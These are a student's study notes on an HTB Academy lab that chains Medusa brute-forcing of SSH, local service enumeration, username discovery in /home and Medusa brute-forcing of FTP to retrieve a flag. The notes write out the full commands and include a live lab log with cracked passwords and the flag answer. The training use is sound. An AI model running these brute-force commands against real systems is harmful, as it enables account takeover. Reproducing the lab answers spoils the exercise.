# Web Services: SSH & FTP Attack Chain (Medusa) — Study Notes

> Source: HTB Academy, Login Brute Forcing (Web Services)
> Status: first pass. See the "To Work On" section at the bottom.

---

## 1. Context: Why SSH and FTP Matter Here

- **SSH**: cryptographic protocol for secure remote login, command execution, file transfer. Encryption makes it stronger than Telnet, but **weak/guessable passwords still undermine it**.
- **FTP**: standard protocol for transferring files to/from a server. Standard FTP sends data, **including login credentials, in cleartext** — vulnerable to both interception and brute forcing.
- This section walks through a **full attack chain**: brute-force SSH → gain access → pivot/recon → discover FTP → brute-force FTP → retrieve a flag.

---

## 2. Step 1: Brute-Forcing SSH

### Scenario
- Known username: `sshuser`.
- Goal: find the password via Medusa.

### Command
```bash
medusa -h <IP> -n <PORT> -u sshuser -P 2023-200_most_used_passwords.txt -M ssh -t 3
```

### Breakdown

| Flag | Meaning |
|---|---|
| `-h <IP>` | Target system's IP address |
| `-n <PORT>` | Port SSH is listening on (typically 22) |
| `-u sshuser` | Known single username |
| `-P 2023-200_most_used_passwords.txt` | Wordlist of 200 most common 2023 passwords |
| `-M ssh` | SSH module |
| `-t 3` | 3 parallel login attempts |

> **Note on `-t`:** higher = faster attack, but also **higher chance of detection** or triggering lockout/security measures on the target. Speed vs. stealth trade-off.

### Example output
```
ACCOUNT FOUND: [ssh] Host: IP User: sshuser Password: 1q2w3e4r5t [SUCCESS]
```

---

## 3. Step 2: Gaining Access via SSH

```bash
ssh sshuser@<IP> -p PORT
```
- Enter the cracked password when prompted.
- Opens an **interactive SSH session** on the remote system.

---

## 4. Step 3: Expanding the Attack Surface (Post-Access Recon)

Once inside, look for **other services/ports** to pivot to.

### Check listening ports/services
```bash
netstat -tulpn | grep LISTEN
```

Example output:
```
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp6       0      0 :::22                   :::*                    LISTEN      -
tcp6       0      0 :::21                   :::*                    LISTEN      -
```
→ Port **21** (commonly FTP) found open, in addition to SSH (22).

### Confirm the service with nmap
```bash
nmap localhost
```

Example output:
```
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
```
→ Confirms an **FTP server** is running locally.

> **Technique to remember:** after gaining a foothold via one service, always enumerate **other locally listening services** (`netstat`, `nmap`) — a classic pivot/privilege-expansion step in a pentest.

---

## 5. Step 4: Identifying the FTP Username

- Explore `/home` directory on the compromised system.
- Finding a folder named `ftpuser` **implies** that's likely the FTP service's username.
- **Takeaway:** filesystem structure (home directories) can leak valid usernames for other services on the same box.

---

## 6. Step 5: Brute-Forcing FTP

### Command
```bash
medusa -h 127.0.0.1 -u ftpuser -P 2020-200_most_used_passwords.txt -M ftp -t 5
```

### Key differences from the SSH attack

| Flag | Meaning |
|---|---|
| `-h 127.0.0.1` | Targets the local system (FTP running locally); explicit IP forces IPv4 |
| `-u ftpuser` | Username discovered via `/home` enumeration |
| `-M ftp` | FTP module instead of SSH |
| `-t 5` | Increased parallelism (5 vs. 3 for SSH) |

### Example output
```
GENERAL: Parallel Hosts: 1 Parallel Logins: 5
GENERAL: Total Hosts: 1
GENERAL: Total Users: 1
GENERAL: Total Passwords: 197
...
ACCOUNT FOUND: [ftp] Host: 127.0.0.1 User: ... Password: ... [SUCCESS]
...
GENERAL: Medusa has finished.
```

---

## 7. Step 6: Retrieving the Flag via FTP

### Connect with the cracked credentials
```bash
ftp ftp://ftpuser:<FTPUSER_PASSWORD>@localhost
```

### Inside the FTP session
```
ftp> ls
-rw-------    1 1001     1001           35 Sep 05 13:17 flag.txt

ftp> get flag.txt
226 Transfer complete.

ftp> exit
221 Goodbye.
```

### Read the downloaded file
```bash
cat flag.txt
# HTB{...}
```

---

## 8. Full Attack Chain Summary (Flow)

```
1. Brute-force SSH (known username, Medusa + wordlist)
          ↓
2. SSH into the target with cracked password
          ↓
3. Enumerate local services (netstat, nmap) → find FTP on port 21
          ↓
4. Discover FTP username via /home directory listing
          ↓
5. Brute-force FTP (Medusa + wordlist)
          ↓
6. Connect via FTP, download flag.txt
          ↓
7. Read the flag
```

> **Big-picture lesson:** one weak password doesn't just expose one service — it can be a **launchpad** for discovering and compromising other services on the same host. This is why reusing passwords internally (ties back to the Credential Stuffing section) is especially dangerous.

---

## 9. Connecting to Earlier Sections

- Same `-M`, `-h`, `-u`, `-P`, `-t` flags covered in the **Medusa** section's syntax table — this is the first fully worked, end-to-end example.
- `2023-200_most_used_passwords.txt` wordlist reused from **Dictionary Attacks** / **Basic HTTP Authentication** sections.
- The **username-from-filesystem-enumeration** trick echoes the **Default Credentials** idea: predictable usernames (and here, discoverable ones) narrow the attack significantly.

---

## 10. Key Terms (Glossary)

- **`netstat -tulpn`**: lists listening TCP/UDP ports and the processes using them
- **`nmap`**: network scanner used here to confirm/identify a service on a port
- **Pivoting**: using access to one system/service to discover or reach another
- **Cleartext**: unencrypted data transmission (standard FTP's major weakness)
- **`ftp://user:pass@host`**: URL-style syntax for connecting to FTP with credentials inline

---

## 11. To Work On

- [ ] Run the full SSH → FTP chain against the HTB lab instance myself, start to finish
- [ ] Practice `netstat -tulpn` and `nmap localhost` on a VM to get comfortable reading the output
- [ ] Try discovering a username from `/home` enumeration on a test system
- [ ] Note safety: capture/test this flow only in the authorized lab environment, not against uncontrolled systems
- [ ] Review FTP's cleartext weakness — look into SFTP/FTPS as the secure alternatives (future topic)
- [ ] Time both brute-force stages and note how `-t` (3 vs. 5) affected speed

## 12. My Notes

-
Question 1
What was the password for the ftpuser?
> medusa -h 154.57.164.83 -n 40291 -u sshuser -P /home/checkmate/Downloads/SecLists/Passwords/Common-Credentials/2023-200_most_used_passwords.txt -M ssh -t 3
 
 2026-10-29 20:38:23 ACCOUNT FOUND: [ssh] Host: 154.57.164.83 User: sshuser Password: 1q2w3e4r5t [SUCCESS]

 >ssh sshuser@154.57.164.83 -p 40291
 sshuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:~$ netstat -tulpn | grep LISTEN
 tcp6       0      0 :::21                   :::*                    LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN 
sshuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:~$ nmap localhost
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
sshuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:/$ cd home/
sshuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:/home$ ls
ftpuser  sshuser

sshuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:/home$ cd sshuser/
sshuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:~$ medusa -h 127.0.0.1 -u ftpuser -P 2020-200_most_used_passwords.txt -M ftp -t 5
ACCOUNT FOUND: [ftp] Host: 127.0.0.1 User: ftpuser Password: qqww1122 [SUCCESS]
Answer: qqww1122

Question 2
After successfully brute-forcing the ssh session, and then logging into the ftp server on the target, what is the full flag found within flag.txt?

shuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:~$ ftp ftp://ftpuser:qqww1122@localhost

ftp> ls
rw-------    1 1001     1001           35 Oct 29 19:33 flag.txt
ftp> get flag.txt
ftp> exit
221 Goodbye.
sshuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:~$ ls
2020-200_most_used_passwords.txt  flag.txt
sshuser@ng-1828724-loginbfservice-efcob-84b7bfdf9c-zmgzd:~$ cat flag.txt 
Answer : HTB{SSH_and_FTP_Bruteforce_Success}